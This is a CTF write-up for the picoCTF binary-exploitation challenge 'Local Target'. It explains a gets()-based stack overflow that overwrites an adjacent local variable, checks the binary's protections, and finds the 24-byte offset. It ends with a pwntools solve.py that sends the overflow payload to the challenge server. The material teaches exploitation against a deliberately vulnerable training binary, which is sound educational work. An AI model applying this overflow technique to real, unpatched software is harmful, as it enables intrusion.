# Local Target

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-51518F275A4AD068`
> Repository: RazEini/ctf-writeups
> Original path: picoCTF/Binary_Exploitation/Local Target/README.md
> Source: https://github.com/RazEini/ctf-writeups/blob/3e5ab2932b4f6d8cd37897816fa662f4bfaa7b40/picoCTF/Binary_Exploitation/Local%20Target/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** picoCTF informational
**Difficulty:** medium

## Description

The challenge provides a binary where the flag is printed only if a specific local variable (num) equals 65 (ASCII 'A'). Since the program initializes num to 64 and provides no explicit logic to modify it, the value must be overwritten via a stack buffer overflow.

## Concept

Analyzing the source code (local-target.c) reveals the use of the unsafe gets() function: The target variable num resides directly after the input buffer on the stack. Overwriting too much data replaces num with multiple bytes (e.g., 0x41414141), making its value far larger than 65. The exact offset where num begins must be identified.

## Objective

Reproduce the documented solution for Local Target and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerability Analysis
- Mitigations & Binary Protections
- Exploit Script (`solve.py`)
- Exploit Script (`solve.py`) (command 2)

## Tools

python, pwntools, gdb, checksec

## Phases

### analysis: Vulnerability Analysis

Analyzing the source code (local-target.c) reveals the use of the unsafe gets() function: The target variable num resides directly after the input buffer on the stack. Overwriting too much data replaces num with multiple bytes (e.g., 0x41414141), making its value far larger than 65. The exact offset where num begins must be identified.

```c
char input[16];
int num = 64;
printf("Enter a string: ");
gets(input);
if (num == 65) {
    print_flag();
}
```

**Expected:** reveals the use of the unsafe gets() function: The target variable num resides directly after the input buffer on the stack.

### analysis: Mitigations & Binary Protections

Offset Identification: Using a De Bruijn pattern in GDB (pattern create 50) or an alphabetical sequence (AAAABBBBCCCC...), inspecting the value of num after gets() confirmed that num is positioned exactly at offset 24 bytes from the start of input.

```bash
gdb ./local-target
gef> checksec
[+] checksec for './local-target'
Canary        : ✘  # Stack Canary disabled -> Allows local variable and return address overwriting
NX            : ✔  # Non-Executable stack (irrelevant, we only modify a local variable)
PIE           : ✔  # PIE enabled (irrelevant, execution flow stays within normal binary logic)
```

### exploitation: Exploit Script (`solve.py`)

Perform the documented Exploit Script (`solve.py`) step.

```python
from pwn import *

# Allows running locally ($ python3 solve.py LOCAL) or remotely ($ python3 solve.py)
if args.LOCAL:
    r = process('./local-target')
else:
    r = remote('saturn.picoctf.net', 57920)

# 24 bytes of padding + 'A' (65 in ASCII) to overwrite num
payload = b'A' * 24 + b'A'

# Send payload when prompted
r.recvuntil(b'Enter a string: ')
r.sendline(payload)

# Receive and display the flag
print(r.recvall().decode())
```

### exploitation: Exploit Script (`solve.py`) (command 2)

Perform the documented Exploit Script (`solve.py`) step.

```bash
# Run against remote server
python3 solve.py

# Run locally
python3 solve.py LOCAL
```

## Lessons Learned

- Stack layout manipulation: variable layout on the stack allows adjacent variables to be selectively overwritten when bounds checking is absent.
- Precise offset determination: overflowing a specific target variable requires finding the exact byte offset through dynamic pattern analysis (e.g., the alphabet technique) rather than random spamming.
- Architecture and little-endianness: on x86_64 systems, multi-byte integers store the least significant byte first. Overwriting a single byte at the variable's starting memory address modifies only its lowest byte, enabling precise scalar variable manipulation.
- Data Corruption vs. Control Flow Hijacking: Unlike exploits targeting the Saved Return Address (RIP/EIP) to redirect control flow, local variable manipulation targets runtime program state directly, avoiding triggers that might be caught by stack protection mechanisms.

## Source

- Repository: `RazEini/ctf-writeups`
- Path: `picoCTF/Binary_Exploitation/Local Target/README.md`
- Commit: `3e5ab2932b4f6d8cd37897816fa662f4bfaa7b40`
- URL: https://github.com/RazEini/ctf-writeups/blob/3e5ab2932b4f6d8cd37897816fa662f4bfaa7b40/picoCTF/Binary_Exploitation/Local%20Target/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
